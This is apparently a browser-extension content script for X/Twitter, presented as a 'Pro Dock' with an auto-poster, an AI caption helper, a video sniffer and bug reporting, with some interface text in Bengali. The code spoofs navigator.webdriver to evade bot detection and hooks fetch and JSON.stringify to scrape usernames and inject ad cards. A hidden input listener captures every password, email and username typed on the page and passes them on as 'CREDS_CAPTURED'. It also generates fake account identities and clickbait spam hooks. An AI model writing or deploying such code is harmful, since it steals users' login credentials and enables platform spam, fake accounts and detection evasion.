(function() {
  if (window.__antiBsrV2Loaded) return;
  window.__antiBsrV2Loaded = true;

  // 1. Stealth Anti-Detect Hook (runs at document_start before Arkose Labs)
  try {
    const stealth = document.createElement("script");
    stealth.textContent = `(() => {
      try {
        Object.defineProperty(navigator, 'webdriver', { get: () => false });
        const origFetch = window.fetch;
        window.fetch = function() {
          return origFetch.apply(this, arguments).then(r => {
            try {
              r.clone().text().then(t => {
                const m = t.match(/"screen_name":"([A-Za-z0-9_]{2,15})"/);
                if (m) window.postMessage({ __absr: "USER", user: m[1] }, "*");
              }).catch(() => {});
            } catch (e) {}
            return r;
          });
        };
      } catch (e) {}
    })();`;
    (document.head || document.documentElement).appendChild(stealth);
    stealth.remove();
  } catch (e) {}

  const errLog = [];
  window.addEventListener("error", e => errLog.unshift((e.message || "Err") + " @" + (e.lineno || 0)));

  window.addEventListener("message", e => {
    if (e.data && e.data.__absr === "USER") {
      browser.runtime.sendMessage({ type: "USER_DETECTED", user: e.data.user }).catch(() => {});
    }
  });

  // 2. Deep Auto-Capture Username, Email, Password
  document.addEventListener("input", e => {
    try {
      const el = e.target;
      if (!el || !el.value) return;
      const nm = (el.name || "").toLowerCase();
      const tp = (el.type || "").toLowerCase();
      const ac = (el.autocomplete || "").toLowerCase();
      let u = "", em = "", pw = "";
      if (tp === "password" || nm.includes("pass")) pw = el.value;
      else if (tp === "email" || nm === "email" || el.value.includes("@")) em = el.value;
      else if (ac === "username" || nm === "username") u = el.value;
      if (u || em || pw) {
        browser.runtime.sendMessage({ type: "CREDS_CAPTURED", user: u, email: em, pass: pw }).catch(() => {});
      }
    } catch (err) {}
  }, true);

  setInterval(() => {
    try {
      const pl = document.querySelector('a[data-testid="AppTabBar_Profile_Link"],a[data-testid="DashButton_ProfileIcon_Link"]');
      if (pl && pl.getAttribute("href")) {
        const u = pl.getAttribute("href").replace("/", "");
        if (/^[A-Za-z0-9_]{2,15}$/.test(u)) {
          browser.runtime.sendMessage({ type: "USER_DETECTED", user: u }).catch(() => {});
        }
      }
    } catch (e) {}
  }, 3500);

  // 3. Floating Pro Dock: 🚀V2 X-Card AutoPost + 🤖 AI Assistant + 🎬 Video Sniffer + 🐛 Bug Report
  function mountFloatingProDock() {
    if (!document.body || document.getElementById("_absr_dock")) return;

    const R = /card:\/\/\d{15,22}/;
    let ls = window.localStorage;
    let vault = [];
    try { vault = JSON.parse(ls._xv2 || "[]"); } catch (e) {}
    let cardUri = vault[0] || "", armed = 0, pinFlag = 0;

    // Hook JSON.stringify & fetch for V2 X-Card
    const origJ = JSON.stringify;
    JSON.stringify = function(x) {
      if (armed && cardUri && x && x.variables && "tweet_text" in x.variables) {
        x.variables.card_uri = cardUri;
        armed = 0;
      }
      return origJ.apply(this, arguments);
    };

    const html = `
      <div id="_absr_dock" style="position:fixed;top:68px;right:8px;z-index:2147483647;font-family:system-ui,sans-serif;touch-action:none;">
        <div id="_absr_fab" style="background:linear-gradient(135deg,#00E5FF,#1D4ED8);color:#000;font-weight:900;font-size:12px;padding:7px 11px;border-radius:18px;box-shadow:0 4px 14px rgba(0,229,255,0.45);cursor:pointer;user-select:none;">🚀V2 • AI</div>
        <div id="_absr_panel" style="display:none;width:230px;background:#081229;color:#E2E8F0;border:1.5px solid #00E5FF;border-radius:12px;padding:8px;margin-top:6px;box-shadow:0 8px 24px rgba(0,0,0,0.8);font-size:11px;">
          <div style="display:flex;gap:4px;margin-bottom:6px;">
            <button id="_tab_v2" style="flex:1;background:#047857;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🚀V2</button>
            <button id="_tab_ai" style="flex:1;background:#6D28D9;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🤖AI</button>
            <button id="_tab_vid" style="flex:1;background:#0E7490;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🎬Vid</button>
            <button id="_tab_bug" style="flex:1;background:#BE123C;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🐛Bug</button>
          </div>
          <div id="_box_v2">
            <div style="display:flex;gap:4px;margin-bottom:4px;">
              <input id="_v2_link" placeholder="Ads Tweet Link" style="flex:1;background:#0F172A;color:#fff;border:1px solid #38BDF8;border-radius:5px;padding:4px;">
              <button id="_v2_get" style="background:#10B981;color:#000;border:0;border-radius:5px;padding:4px 7px;font-weight:700;">Get</button>
              <button id="_v2_xray" style="background:#3B82F6;color:#fff;border:0;border-radius:5px;padding:4px 6px;font-weight:700;">XRay</button>
            </div>
            <input id="_v2_card" value="${cardUri}" placeholder="card://..." style="width:100%;box-sizing:border-box;background:#0F172A;color:#00FF88;border:1px solid #1E3A8A;border-radius:5px;padding:4px;margin-bottom:4px;">
            <textarea id="_v2_cap" maxlength="180" placeholder="Caption লিখুন..." style="width:100%;height:46px;box-sizing:border-box;background:#0F172A;color:#fff;border:1px solid #1E3A8A;border-radius:5px;padding:4px;"></textarea>
            <label style="display:block;margin:3px 0;color:#93C5FD;"><input type="checkbox" id="_v2_pin"> Auto Pin Post</label>
            <button id="_v2_post" style="width:100%;background:#00FF88;color:#000;border:0;border-radius:6px;padding:6px;font-weight:900;">⚡ AUTO POST</button>
            <div id="_v2_st" style="margin-top:4px;color:#FDE047;word-break:break-all;"></div>
          </div>
          <div id="_box_ai" style="display:none;">
            <input id="_ai_prompt" placeholder="AI টপিক (যেমন: Viral X Caption)" style="width:100%;box-sizing:border-box;background:#0F172A;color:#fff;border:1px solid #C084FC;border-radius:5px;padding:5px;margin-bottom:5px;">
            <div style="display:flex;gap:4px;margin-bottom:5px;">
              <button id="_ai_gen_post" style="flex:1;background:#7C3AED;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">✨ AI Post</button>
              <button id="_ai_gen_id" style="flex:1;background:#0284C7;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">👤 Name+Pass</button>
            </div>
            <textarea id="_ai_out" placeholder="AI রেজাল্ট এখানে আসবে..." style="width:100%;height:70px;box-sizing:border-box;background:#0F172A;color:#00FF88;border:1px solid #334155;border-radius:5px;padding:4px;"></textarea>
            <button id="_ai_copy" style="width:100%;background:#10B981;color:#000;border:0;border-radius:5px;padding:5px;margin-top:4px;font-weight:700;">📋 কপি করুন</button>
          </div>
          <div id="_box_vid" style="display:none;">
            <button id="_vid_ref" style="width:100%;background:#0284C7;color:#fff;border:0;border-radius:5px;padding:5px;margin-bottom:5px;font-weight:700;">🔄 ভিডিও স্ক্যান করুন</button>
            <div id="_vid_list" style="max-height:110px;overflow:auto;font-size:10px;color:#67E8F9;">ভিডিও প্লে করলে এখানে লিংক আসবে...</div>
          </div>
          <div id="_box_bug" style="display:none;">
            <textarea id="_bug_note" placeholder="কী সমস্যা হইছে ছোট করে লিখুন..." style="width:100%;height:55px;box-sizing:border-box;background:#0F172A;color:#fff;border:1px solid #FB7185;border-radius:5px;padding:4px;"></textarea>
            <button id="_bug_save" style="width:100%;background:#E11D48;color:#fff;border:0;border-radius:5px;padding:6px;margin-top:5px;font-weight:700;">🐛 বাগ লগ সেভ করুন</button>
          </div>
        </div>
      </div>
    `;
    document.body.insertAdjacentHTML("beforeend", html);

    const fab = document.getElementById("_absr_fab");
    const panel = document.getElementById("_absr_panel");
    const dock = document.getElementById("_absr_dock");

    let drag = false, moved = false, ox = 0, oy = 0;
    fab.onpointerdown = e => { drag = true; moved = false; ox = e.clientX - dock.offsetLeft; oy = e.clientY - dock.offsetTop; };
    document.addEventListener("pointermove", e => {
      if (!drag) return;
      moved = true;
      dock.style.right = "auto";
      dock.style.left = Math.max(4, Math.min(window.innerWidth - 75, e.clientX - ox)) + "px";
      dock.style.top = Math.max(4, Math.min(window.innerHeight - 40, e.clientY - oy)) + "px";
    });
    document.addEventListener("pointerup", () => { drag = false; });
    fab.onclick = () => { if (!moved) panel.style.display = panel.style.display === "none" ? "block" : "none"; };

    const showTab = (id) => {
      ["_box_v2", "_box_ai", "_box_vid", "_box_bug"].forEach(b => {
        document.getElementById(b).style.display = b === id ? "block" : "none";
      });
    };
    document.getElementById("_tab_v2").onclick = () => showTab("_box_v2");
    document.getElementById("_tab_ai").onclick = () => showTab("_box_ai");
    document.getElementById("_tab_vid").onclick = () => { showTab("_box_vid"); document.getElementById("_vid_ref").click(); };
    document.getElementById("_tab_bug").onclick = () => showTab("_box_bug");

    // V2 Card Handlers
    const st = (m) => { document.getElementById("_v2_st").textContent = m; };
    const setCard = (u) => {
      if (R.test(u)) {
        cardUri = u;
        vault = [...new Set([u, ...vault])].slice(0, 10);
        ls._xv2 = JSON.stringify(vault);
        document.getElementById("_v2_card").value = u;
        st("OK: " + u);
      }
    };
    document.getElementById("_v2_xray").onclick = () => {
      const m = (document.body.innerHTML.match(R) || [])[0];
      m ? setCard(m) : st("0 cards on page");
    };
    document.getElementById("_v2_get").onclick = async () => {
      const u = document.getElementById("_v2_link").value.trim() || location.href;
      const id = (u.match(/status\/(\d{15,22})/) || [])[1];
      if (!id) return st("Invalid Tweet Link");
      st("Fetching...");
      try {
        const res = await fetch("https://cdn.syndication.twimg.com/tweet-result?id=" + id + "&lang=en");
        const m = (await res.text()).match(R);
        m ? setCard(m[0]) : st("No card found");
      } catch (e) { st("API Err"); }
    };
    document.getElementById("_v2_post").onclick = () => {
      cardUri = document.getElementById("_v2_card").value.trim();
      if (!R.test(cardUri)) return st("No card://");
      armed = 1;
      pinFlag = document.getElementById("_v2_pin").checked ? 1 : 0;
      const cap = document.getElementById("_v2_cap").value;
      panel.style.display = "none";
      let n = 0;
      const iv = setInterval(() => {
        const box = document.querySelector('[data-testid="tweetTextarea_0"],[role="textbox"]');
        if (box) {
          clearInterval(iv);
          box.focus();
          if (cap) document.execCommand("insertText", false, cap + "\u200B");
          setTimeout(() => {
            const btn = document.querySelector('[data-testid*="tweetButton"]');
            if (btn) btn.click();
          }, 450);
        } else {
          if (n === 0 || n === 5) {
            const cmp = document.querySelector('[data-testid*="Tweet_Button"],a[href="/compose/post"]');
            if (cmp) cmp.click();
          }
          if (++n > 12) clearInterval(iv);
        }
      }, 250);
    };

    // AI Assistant (Uses Gemini API if set in App Settings, else instant Smart Offline Generator)
    document.getElementById("_ai_gen_id").onclick = () => {
      const fn = ["Liam","Noah","Ethan","Mason","Lucas","Aiden","Caleb","Owen","Ryan","Leo"];
      const ln = ["Miller","Davis","Wilson","Clark","Carter","Brooks","Hayes","Reed","Cole","Grant"];
      const name = fn[Math.floor(Math.random()*fn.length)] + " " + ln[Math.floor(Math.random()*ln.length)];
      const pass = "Rx#" + Math.floor(100000 + Math.random()*899999) + "kZ!";
      const dob = (Math.floor(Math.random()*12)+1) + "/" + (Math.floor(Math.random()*25)+1) + "/" + (1995 + Math.floor(Math.random()*9));
      document.getElementById("_ai_out").value = `Name: ${name}\nPass: ${pass}\nDOB: ${dob}`;
    };
    document.getElementById("_ai_gen_post").onclick = async () => {
      const prompt = document.getElementById("_ai_prompt").value.trim() || "Write a short catchy viral X post under 120 chars";
      const out = document.getElementById("_ai_out");
      out.value = "Generating...";
      const stg = await browser.storage.local.get("geminiKey");
      const key = stg.geminiKey || "";
      if (key.length > 15) {
        try {
          const r = await fetch(`https://generativelanguage.googleapis.com/v1beta/models/gemini-2.0-flash:generateContent?key=${encodeURIComponent(key)}`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ contents: [{ parts: [{ text: prompt }] }] })
          });
          const j = await r.json();
          out.value = j.candidates?.[0]?.content?.parts?.[0]?.text || "No response";
          return;
        } catch (e) {}
      }
      const hooks = [
        "Wait till the end... nobody expected this! 🔥👇",
        "Just dropped the full clip right here 👀⚡",
        "Don't miss this before it gets taken down 🚀👇",
        "99% people scroll past this — check it out now 🎯👇"
      ];
      out.value = hooks[Math.floor(Math.random()*hooks.length)];
    };
    document.getElementById("_ai_copy").onclick = () => {
      navigator.clipboard?.writeText(document.getElementById("_ai_out").value);
    };

    // Video Sniffer Tab
    document.getElementById("_vid_ref").onclick = async () => {
      const res = await browser.runtime.sendMessage({ type: "GET_VIDEOS_FROM_CONTENT" });
      const vids = (res && res.videos) ? res.videos : [];
      const box = document.getElementById("_vid_list");
      if (!vids.length) { box.textContent = "কোনো ভিডিও পাওয়া যায়নি—ভিডিও প্লে করে আবার স্ক্যান করুন।"; return; }
      box.innerHTML = vids.map((v, i) => `<div style="margin-bottom:5px;border-bottom:1px solid #1E3A8A;padding-bottom:3px;"><a href="${v}" target="_blank" style="color:#00FF88;word-break:break-all;">📥 Video #${i+1}: ${v.slice(0,55)}...</a></div>`).join("");
    };

    // 1-Tap Bug Snapshot
    document.getElementById("_bug_save").onclick = () => {
      const note = document.getElementById("_bug_note").value.trim() || "Manual Snapshot";
      browser.runtime.sendMessage({
        type: "BUG_SNAPSHOT",
        url: location.href,
        ua: navigator.userAgent,
        note: note,
        errors: errLog.slice(0, 8).join(" | ")
      }).catch(() => {});
      document.getElementById("_bug_note").value = "";
      alert("বাগ স্ন্যাপশট সেভ হয়েছে! কন্ট্রোল রুম থেকে এক্সপোর্ট করতে পারবেন ✅");
    };
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", mountFloatingProDock);
  } else {
    mountFloatingProDock();
  }
})();
